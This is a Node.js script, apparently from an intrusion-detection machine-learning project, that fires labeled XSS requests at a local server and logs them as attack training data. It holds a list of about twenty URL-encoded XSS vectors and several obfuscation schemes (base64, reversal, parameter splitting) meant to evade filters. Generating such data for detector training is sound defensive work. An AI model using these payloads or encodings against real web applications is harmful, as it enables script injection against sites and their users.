const http = require("http");
const fs = require("fs");
const path = require("path");

const SERVER_HOST = "localhost";
const SERVER_PORT = 3000;
const LOG_DIR = "/Users/meenakshikumar/Desktop/machineLearning/ids_mlProject/logs";
const LOG_FILE = path.join(LOG_DIR, "attack_xss.json");

if (!fs.existsSync(LOG_DIR)) {
  fs.mkdirSync(LOG_DIR, { recursive: true });
}

function encodeXSS(payload) {
  const techniques = [
    () => payload,
    () => encodeURIComponent(payload),
    () => payload.replace(/</g, "%3C").replace(/>/g, "%3E"),
    () => Buffer.from(payload).toString("base64"),
    () => payload.split("").reverse().join("").replace(/>/g, "&gt;").replace(/</g, "&lt;"),
  ];
  return techniques[Math.floor(Math.random() * techniques.length)]();
}

function getSubtleXSSPayloads() {
  const baseTerms = [
    "profile", "comment", "message", "bio", "about", "description",
    "title", "name", "review", "feedback", "post", "content",
    "summary", "notes", "details", "info", "status", "update"
  ];
  
  const xssVectors = [
    "%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E",
    "%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E",
    "%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E",
    "%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E",
    "%3Ciframe%20src%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E",
    "%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E",
    "%3Cinput%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%3E",
    "%3Cselect%20onfocus%3Dalert%281%29%20autofocus%3E",
    "%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E",
    "%3Cobject%20data%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E",
    "%3Cembed%20src%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E",
    "%3Csvg%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E%3C%2Fsvg%3E",
    "%3Cdiv%20onmouseover%3Dalert%28%27XSS%27%29%3EHover%3C%2Fdiv%3E",
    "%3Ca%20href%3D%22javascript%3Aalert%28%27XSS%27%29%22%3EClick%3C%2Fa%3E",
    "%3Clink%20rel%3D%22import%22%20href%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E",
    "%3Cbase%20href%3D%22javascript%3Aalert%28%27XSS%27%29%2F%22%3E",
    "%3Cmeta%20http-equiv%3D%22refresh%22%20content%3D%220%3Burl%3Djavascript%3Aalert%28%27XSS%27%29%22%3E",
    "%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E",
    "%3Canimation%20onstart%3Dalert%28%27XSS%27%29%3E",
    "%3Cform%20action%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E%3Cinput%20type%3D%22submit%22%3E%3C%2Fform%3E"
  ];
  
  const payloads = [];
  
  for (let i = 0; i < 30; i++) {
    const term = baseTerms[i % baseTerms.length];
    const vector = xssVectors[i % xssVectors.length];
    
    const obfTypes = [
      () => term + " " + vector,
      () => term + "%20" + vector,
      () => encodeURI(term + " " + vector),
      () => Buffer.from(term + " " + vector).toString("base64"),
      () => term + "?" + vector.split("%20").join("&" + term + "="),
    ];
    
    const obfType = obfTypes[i % obfTypes.length];
    payloads.push({ field: baseTerms[i % baseTerms.length], value: obfType() });
  }
  
  return payloads;
}

function sendRequest(endpoint, payload, callback) {
  const data = JSON.stringify(payload);
  const options = {
    hostname: SERVER_HOST,
    port: SERVER_PORT,
    path: endpoint,
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(data),
      "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
      "X-Request-Label": "attack",
      "X-Attack-Type": "xss"
    }
  };

  const req = http.request(options, (res) => {
    let body = "";
    res.on("data", (chunk) => { body += chunk; });
    res.on("end", () => callback(null, res.statusCode, body));
  });

  req.on("error", (err) => callback(err));
  req.write(data);
  req.end();
}

function runXSSAttacks(count = 30, minDelay = 50, maxDelay = 200) {
  const logs = [];
  const payloads = getSubtleXSSPayloads();
  
  console.log(`Starting subtle XSS simulation (${count} requests)...`);
  
  payloads.slice(0, count).forEach((payloadData, i) => {
    const delay = Math.floor(Math.random() * (maxDelay - minDelay)) + minDelay;
    
    setTimeout(() => {
      const payload = {};
      payload[payloadData.field] = payloadData.value;
      
      const endpoints = ["/search", "/data", "/"];
      const endpoint = endpoints[i % endpoints.length];
      
      sendRequest(endpoint, payload, (err, statusCode, body) => {
        logs.push({
          timestamp: new Date().toISOString(),
          type: "xss",
          endpoint: endpoint,
          payload: payload,
          payload_length: JSON.stringify(payload).length,
          url_length: endpoint.length + payloadData.field.length + payloadData.value.length,
          status: statusCode || "error",
          error: err ? err.message : null
        });
        
        if (logs.length === count) {
          saveLogs(logs);
        }
      });
    }, i * delay);
  });
}

function saveLogs(logs) {
  fs.writeFileSync(LOG_FILE, JSON.stringify(logs, null, 2));
  console.log(`XSS simulation complete. ${logs.length} requests logged.`);
}

runXSSAttacks(15, 150, 300);
